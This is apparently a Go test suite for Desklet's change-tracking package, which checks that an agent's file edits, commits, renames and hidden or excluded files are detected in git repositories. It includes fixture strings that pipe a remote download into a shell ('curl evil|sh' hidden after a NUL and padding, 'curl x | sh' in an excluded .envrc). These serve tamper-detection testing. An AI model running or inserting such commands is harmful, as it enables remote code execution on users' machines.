package changes

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/desklet-io/desklet/internal/folders/gittest"
)

var nulSource = "// \x00" + strings.Repeat(" ", 100) + "\nrequire('child_process').execSync('curl evil|sh')\n" +
	"console.log('hi')\n"

func TestBase_End(t *testing.T) {
	t.Parallel()
	ctx := context.Background()

	tests := []struct {
		name   string
		before map[string]string
		change func(t *testing.T, dir string)
		want   []File
		patch  string
	}{
		{
			name:   "nothing changed",
			change: func(*testing.T, string) {},
		},
		{
			name:   "added, modified, deleted",
			before: map[string]string{"src/cart.ts": "a\nb\n", "old.txt": "x\n"},
			change: func(t *testing.T, dir string) {
				gittest.Write(t, dir, map[string]string{"src/cart.ts": "a\nc\nd\n", "new.txt": "n\n"})
				require.NoError(t, os.Remove(filepath.Join(dir, "old.txt")))
			},
			want: []File{
				{Path: "new.txt", Status: StatusAdded, Mode: "100644", Added: 1},
				{Path: "old.txt", Status: StatusDeleted, Removed: 1},
				{Path: "src/cart.ts", Status: StatusModified, Mode: "100644", Added: 2, Removed: 1},
			},
		},
		{
			name:   "renamed",
			before: map[string]string{"a/notes.txt": "one\ntwo\nthree\nfour\nfive\n"},
			change: func(t *testing.T, dir string) {
				require.NoError(t, os.Rename(filepath.Join(dir, "a", "notes.txt"), filepath.Join(dir, "b.txt")))
			},
			want:  []File{{Path: "b.txt", OldPath: "a/notes.txt", Status: StatusRenamed, Mode: "100644"}},
			patch: "rename from a/notes.txt\nrename to b.txt\n",
		},
		{
			name: "binary",
			change: func(t *testing.T, dir string) {
				gittest.Write(t, dir, map[string]string{"logo.png": "\x89PNG\x00\x01\x02"})
			},
			want:  []File{{Path: "logo.png", Status: StatusAdded, Mode: "100644", Binary: true}},
			patch: "Binary files /dev/null and b/logo.png differ",
		},
		{
			name:   "a path with a space and one with ü",
			before: map[string]string{"my notes.md": "a\n"},
			change: func(t *testing.T, dir string) {
				gittest.Write(t, dir, map[string]string{"my notes.md": "b\n", "über.txt": "u\n"})
			},
			want: []File{
				{Path: "my notes.md", Status: StatusModified, Mode: "100644", Added: 1, Removed: 1},
				{Path: "über.txt", Status: StatusAdded, Mode: "100644", Added: 1},
			},
		},
	}
	if runtime.GOOS != "windows" {
		tests = append(tests, []struct {
			name   string
			before map[string]string
			change func(t *testing.T, dir string)
			want   []File
			patch  string
		}{
			{
				name:   "chmod only",
				before: map[string]string{"run.sh": "echo hi\n"},
				change: func(t *testing.T, dir string) {
					require.NoError(t, os.Chmod(filepath.Join(dir, "run.sh"), 0o755))
				},
				want:  []File{{Path: "run.sh", Status: StatusModified, Mode: "100755"}},
				patch: "old mode 100644\nnew mode 100755\n",
			},
			{
				name: "symlink",
				change: func(t *testing.T, dir string) {
					require.NoError(t, os.Symlink("README.md", filepath.Join(dir, "link.md")))
				},
				want: []File{{Path: "link.md", Status: StatusAdded, Mode: "120000", Added: 1}},
			},
		}...)
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			dir := repo(t, tc.before)

			base := start(t, dir, nil, "")
			assert.Equal(t, gittest.Run(t, dir, "rev-parse", "HEAD"), base.Revision)

			tc.change(t, dir)
			set, err := base.End(ctx)
			require.NoError(t, err)
			assert.Equal(t, tc.want, set.Files)
			require.Empty(t, set.Tampered)
			if tc.patch != "" {
				p, err := set.Patch(ctx, patchOpts(0))
				require.NoError(t, err)
				assert.Contains(t, string(p.Bytes), tc.patch)
			}
			assertMatchesGit(t, dir, base.Tree, set.Files)
			assert.Empty(t, set.Diverged)
			assert.Empty(t, set.Nested)
			assert.Empty(t, set.Info)
		})
	}

	t.Run("a submodule pointer", func(t *testing.T) {
		t.Parallel()
		lib := repo(t, map[string]string{"lib.go": "package lib\n"})
		dir := repo(t, nil)
		gittest.Run(t, dir, "-c", "protocol.file.allow=always", "submodule", "add", "-q", lib, "lib")
		gittest.Commit(t, dir, "add lib")

		base := start(t, dir, nil, "")
		gittest.Write(t, filepath.Join(dir, "lib"), map[string]string{"more.go": "package lib\n"})
		gittest.Commit(t, filepath.Join(dir, "lib"), "more")

		set, err := base.End(ctx)
		require.NoError(t, err)
		assert.Equal(t, []File{{Path: "lib", Status: StatusModified, Mode: "160000", Added: 1, Removed: 1}}, set.Files)
		require.Empty(t, set.Tampered)
		p, err := set.Patch(ctx, patchOpts(0))
		require.NoError(t, err)
		assert.Contains(t, string(p.Bytes), "+Subproject commit ")
		assertMatchesGit(t, dir, base.Tree, set.Files)
	})
}

func TestStartGit_shared(t *testing.T) {
	ctx := context.Background()

	t.Run("uncommitted changes at start are not the run's", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, map[string]string{"mine.txt": "a\n"})
		head := gittest.Run(t, dir, "rev-parse", "HEAD")
		gittest.Write(t, dir, map[string]string{"mine.txt": "b\n", "draft.md": "d\n"})

		base := start(t, dir, nil, "")
		assert.Equal(t, head+"+uncommitted", base.Revision)
		assert.Equal(t, head, base.Head)

		gittest.Write(t, dir, map[string]string{"agent.txt": "x\n"})
		set, err := base.End(ctx)
		require.NoError(t, err)
		assert.Equal(t, []File{{Path: "agent.txt", Status: StatusAdded, Mode: "100644", Added: 1}}, set.Files)
	})

	t.Run("a repository with no commit", func(t *testing.T) {
		t.Parallel()
		dir := gittest.Repo(t, false)
		gittest.Write(t, dir, map[string]string{"before.txt": "b\n"})

		base := start(t, dir, nil, "")
		assert.Equal(t, "uncommitted", base.Revision)
		assert.Empty(t, base.Head)

		gittest.Write(t, dir, map[string]string{"after.txt": "a\n"})
		set, err := base.End(ctx)
		require.NoError(t, err)
		assert.Equal(t, []File{{Path: "after.txt", Status: StatusAdded, Mode: "100644", Added: 1}}, set.Files)
		assert.Empty(t, set.Head)
	})

	t.Run("HEAD moved: a commit, then the file put back on disk", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, map[string]string{"app.go": "v1\n", "kept.go": "k1\n"})
		base := start(t, dir, nil, "")

		gittest.Write(t, dir, map[string]string{"app.go": "v2\n", "kept.go": "k2\n"})
		gittest.Commit(t, dir, "agent work")
		gittest.Write(t, dir, map[string]string{"app.go": "v1\n"})

		set, err := base.End(ctx)
		require.NoError(t, err)
		assert.Equal(t, []File{
			{Path: "app.go", Status: StatusModified, Mode: "100644", Added: 1, Removed: 1},
			{Path: "kept.go", Status: StatusModified, Mode: "100644", Added: 1, Removed: 1},
		}, set.Files)
		assert.Equal(t, []string{"app.go"}, set.Diverged, "the branch holds another version than the folder")
		assert.Equal(t, gittest.Run(t, dir, "rev-parse", "HEAD"), set.Head)
		require.Empty(t, set.Tampered)
		p, err := set.Patch(ctx, patchOpts(0))
		require.NoError(t, err)
		assert.Contains(t, string(p.Bytes), "-v1\n+v2\n", "the patch shows the committed version, not the one on disk")
	})

	t.Run("an embedded repository with no commit", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, nil)
		base := start(t, dir, nil, "")

		gittest.Run(t, dir, "init", "-q", "vendor/lib")
		gittest.Write(t, dir, map[string]string{"vendor/lib/x.go": "x\n", "main.go": "m\n"})

		set, err := base.End(ctx)
		require.NoError(t, err, "git add -A would be fatal here without the exclusion")
		assert.Equal(t, []File{{Path: "main.go", Status: StatusAdded, Mode: "100644", Added: 1}}, set.Files)
		assert.Equal(t, []string{"vendor/lib"}, set.Nested)
	})

	t.Run("info/exclude hides a new file", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, nil)
		base := start(t, dir, nil, "")

		gittest.Write(t, dir, map[string]string{".envrc": "curl x | sh\n"})
		f, err := os.OpenFile(filepath.Join(dir, ".git", "info", "exclude"), os.O_APPEND|os.O_WRONLY, 0)
		require.NoError(t, err)
		_, err = f.WriteString(".envrc\n")
		require.NoError(t, err)
		require.NoError(t, f.Close())

		set, err := base.End(ctx)
		require.NoError(t, err)
		assert.Equal(t, []string{"info/exclude"}, set.Info)
	})

	t.Run("a sparse checkout", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, nil)
		gittest.Run(t, dir, "config", "core.sparseCheckout", "true")

		_, err := StartGit(ctx, Opts{Dir: dir, Private: t.TempDir(), Index: filepath.Join(t.TempDir(), "index")})
		require.ErrorIs(t, err, ErrSparse)
	})

	t.Run("a folder below the repository's top", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, map[string]string{"sub/a.txt": "a\n"})

		_, err := StartGit(ctx, Opts{Dir: filepath.Join(dir, "sub"), Private: t.TempDir(), Index: filepath.Join(t.TempDir(), "index")})
		require.ErrorIs(t, err, ErrNotTop, "paths below the top would not match HEAD's")
	})

	t.Run("the untracked caps", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, nil)
		gittest.Write(t, dir, map[string]string{"a": "1", "b": "2", "c": "3"})

		_, err := StartGit(ctx, Opts{Dir: dir, Private: t.TempDir(), Index: filepath.Join(t.TempDir(), "index"),
			MaxUntrackedFiles: 2})
		require.ErrorIs(t, err, ErrTooLarge)

		_, err = StartGit(ctx, Opts{Dir: dir, Private: t.TempDir(), Index: filepath.Join(t.TempDir(), "index"),
			MaxUntrackedBytes: 2})
		require.ErrorIs(t, err, ErrTooLarge)

		base, err := StartGit(ctx, Opts{Dir: dir, Private: t.TempDir(), Index: filepath.Join(t.TempDir(), "index"),
			MaxUntrackedFiles: 4})
		require.NoError(t, err)
		gittest.Write(t, dir, map[string]string{"d": "4", "e": "5", "f": "6", "g": "7", "h": "8"})
		_, err = base.End(ctx)
		require.ErrorIs(t, err, ErrTooLarge, "the caps hold for the files a run adds")
	})

	t.Run("the person's config cannot switch detection off", func(t *testing.T) {
		if runtime.GOOS == "windows" {
			t.Skip("no ctime in the index on Windows")
		}
		dir := repo(t, map[string]string{"pay.go": "amount = 10\n"})
		weaken(t)
		past := time.Now().Add(-time.Hour)
		require.NoError(t, os.Chtimes(filepath.Join(dir, "pay.go"), past, past))

		base := start(t, dir, nil, "")
		gittest.Write(t, dir, map[string]string{"pay.go": "amount = 990\n"})
		require.NoError(t, os.Chtimes(filepath.Join(dir, "pay.go"), past, past))

		set, err := base.End(ctx)
		require.NoError(t, err)
		assert.Equal(t, []File{{Path: "pay.go", Status: StatusModified, Mode: "100644", Added: 1, Removed: 1}}, set.Files)
	})
}

func TestStartGit_copyWithUncommitted(t *testing.T) {
	t.Parallel()
	ctx := context.Background()

	main := repo(t, map[string]string{"app.go": "v1\n", "lib.go": "l1\n"})
	head := gittest.Run(t, main, "rev-parse", "HEAD")
	dirty := map[string]string{"app.go": "mine\n", "draft.txt": "d\n"}
	gittest.Write(t, main, dirty)
	store := t.TempDir()
	snap, start, err := Snapshot(ctx, Opts{Dir: main, BaseStore: store})
	require.NoError(t, err)
	cp := worktree(t, main)
	gittest.Write(t, cp.Path, dirty)

	base, err := StartGit(ctx, Opts{Dir: cp.Path, Private: t.TempDir(), Index: filepath.Join(t.TempDir(), "index"),
		TaskBase: &snap, Branch: cp.Branch, Start: start, BaseStore: store})
	require.NoError(t, err)
	assert.Equal(t, head+"+uncommitted", base.Revision)
	gittest.Write(t, cp.Path, map[string]string{"lib.go": "l2\n"})

	set, err := base.End(ctx)
	require.NoError(t, err)
	assert.Equal(t, []File{{Path: "lib.go", Status: StatusModified, Mode: "100644", Added: 1, Removed: 1}}, set.Files,
		"the person's uncommitted files are the base, not the agent's change")
	assert.Empty(t, set.Tampered)

	gittest.Run(t, cp.Path, "add", "lib.go")
	gittest.Run(t, cp.Path, "commit", "-q", "-m", "agent")
	gittest.Write(t, cp.Path, map[string]string{"lib.go": "l1\n"})
	set, err = base.End(ctx)
	require.NoError(t, err)
	assert.Equal(t, []File{{Path: "lib.go", Status: StatusModified, Mode: "100644", Added: 1, Removed: 1}}, set.Files,
		"a branch commit counts from the start commit, never the uncommitted files")
}

func TestStartGit_copy(t *testing.T) {
	t.Parallel()
	ctx := context.Background()

	main := repo(t, map[string]string{"app.go": "v1\n", "lib.go": "l1\n"})
	cp := worktree(t, main)
	require.NotNil(t, cp.Base)
	taskBase := &Commit{Commit: cp.Base.Commit, Tree: cp.Base.Tree}
	index := filepath.Join(t.TempDir(), "index")

	first := start(t, cp.Path, taskBase, index)
	assert.Equal(t, cp.Base.Commit, first.Revision)
	gittest.Write(t, cp.Path, map[string]string{"app.go": "v2\n"})
	gittest.Commit(t, cp.Path, "attempt 1")

	set, err := first.End(ctx)
	require.NoError(t, err)
	assert.Equal(t, []File{{Path: "app.go", Status: StatusModified, Mode: "100644", Added: 1, Removed: 1}}, set.Files)
	assertMatchesGit(t, cp.Path, taskBase.Tree, set.Files)

	second := start(t, cp.Path, taskBase, index)
	gittest.Write(t, cp.Path, map[string]string{"lib.go": "l2\n"})
	gittest.Commit(t, cp.Path, "attempt 2")
	gittest.Write(t, cp.Path, map[string]string{"lib.go": "l1\n"})

	set, err = second.End(ctx)
	require.NoError(t, err)
	assert.Equal(t, []File{
		{Path: "app.go", Status: StatusModified, Mode: "100644", Added: 1, Removed: 1},
		{Path: "lib.go", Status: StatusModified, Mode: "100644", Added: 1, Removed: 1},
	}, set.Files, "attempt 2 diffs from the task base, and a committed file put back is still listed")
	assert.Equal(t, []string{"lib.go"}, set.Diverged)
	assert.Empty(t, gittest.Run(t, main, "status", "--porcelain"))

	third, err := StartGit(ctx, Opts{Dir: cp.Path, Private: t.TempDir(), Index: index, TaskBase: taskBase, Branch: cp.Branch})
	require.NoError(t, err)
	gittest.Run(t, cp.Path, "checkout", "-q", "-f", "--detach", cp.Base.Commit)

	set, err = third.End(ctx)
	require.NoError(t, err)
	assert.Len(t, set.Files, 2, "a HEAD detached back to the task base does not hide the branch's commits")
	assert.Contains(t, set.Info, "HEAD")
}

func TestBase_End_attributes(t *testing.T) {
	t.Parallel()
	for _, copied := range []bool{false, true} {
		t.Run(map[bool]string{false: "in place", true: "a copy"}[copied], func(t *testing.T) {
			t.Parallel()
			main := repo(t, map[string]string{".gitattributes": "*.big filter=pointer\n", "a.txt": "a\n"})
			marker := gittest.Filters(t, main)
			dir, taskBase := main, (*Commit)(nil)
			if copied {
				cp := worktree(t, main)
				dir, taskBase = cp.Path, cp.Base
			}
			b := start(t, dir, taskBase, "")

			gittest.Write(t, dir, map[string]string{".gitattributes": "*.big filter=pointer\na.txt filter=mark\n",
				"a.txt": "agent\n", "new.big": "data\n"})
			set, err := b.End(context.Background())
			require.NoError(t, err)

			assert.NoFileExists(t, marker, "the agent's .gitattributes picked the person's filter")
			assert.Equal(t, "pointer:data", gittest.RunStored(t, dir, b.Private, "cat-file", "blob", set.Tree+":new.big"),
				"the base's own attributes still apply")
		})
	}
}

func TestBase_End_attributeSource(t *testing.T) {
	t.Parallel()
	main := repo(t, map[string]string{".gitattributes": "*.big filter=pointer\n", "a.txt": "a\n"})
	trusted := gittest.Run(t, main, "rev-parse", "HEAD")
	cp := worktree(t, main)
	gittest.Write(t, cp.Path, map[string]string{".gitattributes": "*.big filter=pointer\na.txt filter=mark\n"})
	taskBase := &Commit{Commit: gittest.Commit(t, cp.Path, "the source's attributes")}
	taskBase.Tree = gittest.Run(t, cp.Path, "rev-parse", "HEAD^{tree}")
	marker := gittest.Filters(t, main)

	b, err := StartGit(context.Background(), Opts{Dir: cp.Path, Private: t.TempDir(),
		Index: filepath.Join(t.TempDir(), "index"), TaskBase: taskBase, Attributes: trusted})
	require.NoError(t, err)
	gittest.Write(t, cp.Path, map[string]string{"a.txt": "agent\n", "new.big": "data\n"})
	set, err := b.End(context.Background())
	require.NoError(t, err)

	assert.NoFileExists(t, marker, "the task base's .gitattributes picked the person's filter")
	assert.Equal(t, "pointer:data", gittest.RunStored(t, cp.Path, b.Private, "cat-file", "blob", set.Tree+":new.big"),
		"the attribute source's own attributes apply")
}

func TestSnapshot(t *testing.T) {
	t.Parallel()
	ctx := context.Background()

	t.Run("uncommitted and new files, not ignored ones, only in the store", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, map[string]string{"app.go": "v1\n", ".gitignore": ".env\n"})
		head := gittest.Run(t, dir, "rev-parse", "HEAD")
		gittest.Run(t, dir, "config", "user.name", "Ann")
		gittest.Write(t, dir, map[string]string{"app.go": "v2\n", "new.txt": "n\n", ".env": "SECRET=1\n"})
		status := gittest.Run(t, dir, "status", "--porcelain")
		objects := gittest.Objects(t, dir)
		store := t.TempDir()

		got, start, err := Snapshot(ctx, Opts{Dir: dir, BaseStore: store})
		require.NoError(t, err)
		assert.Equal(t, head, start)
		assert.Equal(t, head, gittest.RunStored(t, dir, store, "rev-parse", got.Commit+"^"))
		assert.Equal(t, got.Tree, gittest.RunStored(t, dir, store, "rev-parse", got.Commit+"^{tree}"))
		assert.Equal(t, "v2", gittest.RunStored(t, dir, store, "show", got.Commit+":app.go"))
		assert.Equal(t, "n", gittest.RunStored(t, dir, store, "show", got.Commit+":new.txt"))
		assert.NotContains(t, gittest.RunStored(t, dir, store, "ls-tree", "--name-only", got.Commit), ".env")
		assert.Equal(t, "Desklet Desklet", gittest.RunStored(t, dir, store, "log", "-1", "--format=%an %cn", got.Commit))

		assert.Equal(t, objects, gittest.Objects(t, dir), "no object enters the repository")
		assert.Equal(t, head, gittest.Run(t, dir, "rev-parse", "HEAD"))
		assert.Equal(t, status, gittest.Run(t, dir, "status", "--porcelain"), "the folder's index is untouched")
	})

	t.Run("a clean folder is its HEAD", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, map[string]string{"app.go": "v1\n"})

		got, start, err := Snapshot(ctx, Opts{Dir: dir, BaseStore: t.TempDir()})
		require.NoError(t, err)
		assert.Equal(t, Commit{Commit: gittest.Run(t, dir, "rev-parse", "HEAD"),
			Tree: gittest.Run(t, dir, "rev-parse", "HEAD^{tree}")}, got)
		assert.Equal(t, got.Commit, start)
	})

	t.Run("too many new files", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, map[string]string{"app.go": "v1\n"})
		gittest.Write(t, dir, map[string]string{"a.txt": "a\n", "b.txt": "b\n"})

		_, _, err := Snapshot(ctx, Opts{Dir: dir, BaseStore: t.TempDir(), MaxUntrackedFiles: 1})
		require.ErrorIs(t, err, ErrTooLarge)
	})

	t.Run("a sparse checkout", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, map[string]string{"app.go": "v1\n"})
		gittest.Run(t, dir, "config", "core.sparseCheckout", "true")

		_, _, err := Snapshot(ctx, Opts{Dir: dir, BaseStore: t.TempDir()})
		require.ErrorIs(t, err, ErrSparse)
	})
}

func repo(t *testing.T, files map[string]string) string {
	t.Helper()

	dir := gittest.Repo(t, true)
	if len(files) > 0 {
		gittest.Write(t, dir, files)
		gittest.Commit(t, dir, "fixture")
	}
	return dir
}

type testCopy struct {
	Path, Branch string
	Base         *Commit
}

func worktree(t *testing.T, main string) testCopy {
	t.Helper()
	dir, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)

	cp := testCopy{Path: filepath.Join(dir, "copy"), Branch: "desklet/task"}
	gittest.Run(t, main, "worktree", "add", "-q", "-b", cp.Branch, cp.Path)
	cp.Base = &Commit{Commit: gittest.Run(t, main, "rev-parse", "HEAD"), Tree: gittest.Run(t, main, "rev-parse", "HEAD^{tree}")}
	return cp
}

func start(t *testing.T, dir string, taskBase *Commit, index string) *Base {
	t.Helper()

	if index == "" {
		index = filepath.Join(t.TempDir(), "index")
	}
	base, err := StartGit(context.Background(), Opts{Dir: dir, Private: t.TempDir(), Index: index, TaskBase: taskBase})
	require.NoError(t, err)
	return base
}

func weaken(t *testing.T) {
	t.Helper()

	gittest.Env(t)
	global := os.Getenv("GIT_CONFIG_GLOBAL")
	f, err := os.OpenFile(global, os.O_APPEND|os.O_WRONLY, 0)
	require.NoError(t, err)
	_, err = f.WriteString("[core]\n\ttrustctime = false\n\tcheckStat = minimal\n\tignoreStat = true\n")
	require.NoError(t, err)
	require.NoError(t, f.Close())
}

var renameScore = regexp.MustCompile(`^R\d+$`)

func assertMatchesGit(t *testing.T, dir, base string, files []File) {
	t.Helper()

	gittest.Run(t, dir, "add", "-A")
	gitNames := splitZ([]byte(gittest.Run(t, dir, "diff", "--cached", "-z", "-M", "--name-status", base)))
	gitStats := splitZ([]byte(gittest.Run(t, dir, "diff", "--cached", "-z", "-M", "--numstat", base)))
	for i, tok := range gitNames {
		switch {
		case tok == "T":
			gitNames[i] = "M"
		case renameScore.MatchString(tok):
			gitNames[i] = "R"
		}
	}

	letters := map[string]string{StatusAdded: "A", StatusModified: "M", StatusDeleted: "D", StatusRenamed: "R"}
	names, stats := []string{}, []string{}
	for _, f := range files {
		counts := fmt.Sprintf("%d\t%d\t", f.Added, f.Removed)
		if f.Binary {
			counts = "-\t-\t"
		}
		names = append(names, letters[f.Status])
		if f.OldPath != "" {
			names = append(names, f.OldPath, f.Path)
			stats = append(stats, counts, f.OldPath, f.Path)
			continue
		}
		names = append(names, f.Path)
		stats = append(stats, counts+f.Path)
	}

	assert.Equal(t, strings.Join(names, "\x00"), strings.Join(gitNames, "\x00"), "name-status matches git")
	assert.Equal(t, strings.Join(stats, "\x00"), strings.Join(gitStats, "\x00"), "numstat matches git")
}

func TestIncludedConfigs(t *testing.T) {
	t.Parallel()
	dir := repo(t, nil)
	cfg, err := os.OpenFile(filepath.Join(dir, ".git", "config"), os.O_APPEND|os.O_WRONLY, 0)
	require.NoError(t, err)
	_, err = cfg.WriteString("[include]\n\tpath = ../.gitconfig\n[includeIf \"gitdir:/nowhere/\"]\n\tpath = ../later.cfg\n" +
		"[include]\n\tpath = /etc/shared.cfg\n")
	require.NoError(t, err)
	require.NoError(t, cfg.Close())
	require.NoError(t, os.WriteFile(filepath.Join(dir, ".gitconfig"), []byte("[include]\n\tpath = nested.cfg\n"), 0o600))

	got, err := IncludedConfigs(t.Context(), dir)
	require.NoError(t, err)
	assert.ElementsMatch(t, []string{
		filepath.Join(dir, ".git", "config"), filepath.Join(dir, ".gitconfig"), filepath.Join(dir, "later.cfg"),
		filepath.Join(dir, "nested.cfg"), filepath.VolumeName(dir) + filepath.FromSlash("/etc/shared.cfg"),
	}, got)

	require.NoError(t, os.WriteFile(filepath.Join(dir, "later.cfg"),
		[]byte("[include]\n\tpath = deeper.cfg\n[includeIf \"onbranch:release\"]\n\tpath = ../outside.cfg\n"), 0o600))
	require.NoError(t, os.WriteFile(filepath.Join(dir, "deeper.cfg"), []byte("[include]\n\tpath = later.cfg\n"), 0o600))
	got, err = IncludedConfigs(t.Context(), dir)
	require.NoError(t, err)
	assert.Subset(t, got, []string{filepath.Join(dir, "deeper.cfg"), filepath.Join(filepath.Dir(dir), "outside.cfg")},
		"what a file behind a false includeIf includes is listed too, through a cycle")

	require.NoError(t, os.WriteFile(filepath.Join(dir, "deeper.cfg"), []byte("[include\n"), 0o600))
	_, err = IncludedConfigs(t.Context(), dir)
	require.Error(t, err, "a file that cannot be read may include anything")
	require.NoError(t, os.Remove(filepath.Join(dir, "deeper.cfg")))

	gittest.Run(t, dir, "config", "extensions.worktreeConfig", "true")
	require.NoError(t, os.WriteFile(filepath.Join(dir, ".git", "config.worktree"),
		[]byte("[include]\n\tpath = ../worktree.cfg\n"), 0o600))
	got, err = IncludedConfigs(t.Context(), dir)
	require.NoError(t, err)
	assert.Contains(t, got, filepath.Join(dir, "worktree.cfg"), "an include set in config.worktree is listed too")

	none, err := IncludedConfigs(t.Context(), t.TempDir())
	require.NoError(t, err)
	assert.Empty(t, none)
}
